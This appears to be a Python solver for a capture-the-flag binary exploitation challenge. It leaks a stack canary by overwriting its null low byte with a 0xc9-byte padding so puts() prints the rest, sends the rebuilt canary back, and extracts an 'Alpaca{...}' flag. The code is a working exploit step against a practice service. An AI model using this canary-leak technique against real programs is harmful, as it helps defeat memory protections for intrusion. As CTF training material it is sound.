"""canary-leak pipe solver: `metis remote pipe RUN latest -- python3 -I canary_pipe.py`.

Overwrite the canary's NUL low byte so puts() prints the rest, then send it back.
If the leaked canary contains \\n or \\0 the leak is unusable; a pipe cannot
reconnect, so print RETRY to stderr and exit 2 (rerun the pipe).
stdout -> service, service -> stdin. All logs go to stderr.
"""
import re
import select
import sys
import time

IN = sys.stdin.buffer
OUT = sys.stdout.buffer
FLAG_RE = re.compile(rb"Alpaca\{[^}\n]*\}")


def log(*args):
    print(*args, file=sys.stderr, flush=True)


def send(data):
    OUT.write(data)
    OUT.flush()


class Pipe:
    """Buffered reader over stdin with select timeouts. EOF sets self.eof."""

    def __init__(self):
        self.buf = b""
        self.eof = False

    def fill(self, timeout):
        if self.eof:
            return False
        r, _, _ = select.select([IN], [], [], timeout)
        if not r:
            return False
        chunk = IN.read1(65536)
        if not chunk:
            self.eof = True
            return False
        self.buf += chunk
        return True

    def recvuntil(self, marker, timeout=30.0):
        deadline = time.monotonic() + timeout
        while marker not in self.buf:
            left = deadline - time.monotonic()
            if self.eof or left <= 0:
                data, self.buf = self.buf, b""
                return data
            self.fill(left)
        i = self.buf.index(marker) + len(marker)
        data, self.buf = self.buf[:i], self.buf[i:]
        return data

    def readline(self, timeout=30.0):
        return self.recvuntil(b"\n", timeout)

    def drain(self, idle=10.0, total=60.0):
        """Read until EOF, idle timeout, or a complete flag is seen."""
        deadline = time.monotonic() + total
        while not self.eof and time.monotonic() < deadline:
            if FLAG_RE.search(self.buf):
                self.fill(0.5)
                break
            if not self.fill(min(idle, deadline - time.monotonic())):
                break
        data, self.buf = self.buf, b""
        return data


def report_flag(data):
    for m in FLAG_RE.findall(data):
        log("FLAG:", m.decode(errors="replace"))


def main():
    p = Pipe()
    p.recvuntil(b"Input:\n", timeout=15.0)
    send(b"A" * 0xc9)
    p.recvuntil(b"Output:\n", timeout=15.0)
    line = p.recvuntil(b"\nCanary?\n", timeout=15.0)
    if b"\nCanary?" not in line:
        log("no Canary? prompt; got", line[-200:])
        return 1
    leak = line[0xc9:line.index(b"\nCanary?")][:7]
    if len(leak) < 7 or b"\n" in leak or b"\x00" in leak:
        log(f"RETRY: unusable canary leak {leak.hex()} (contains \\n or \\0)")
        return 2
    canary = b"\x00" + leak
    log("canary", canary.hex())
    send(canary)
    out = p.drain(idle=15.0, total=30.0)
    log(out.decode(errors="replace"))
    report_flag(out)
    return 0


if __name__ == "__main__":
    sys.exit(main())
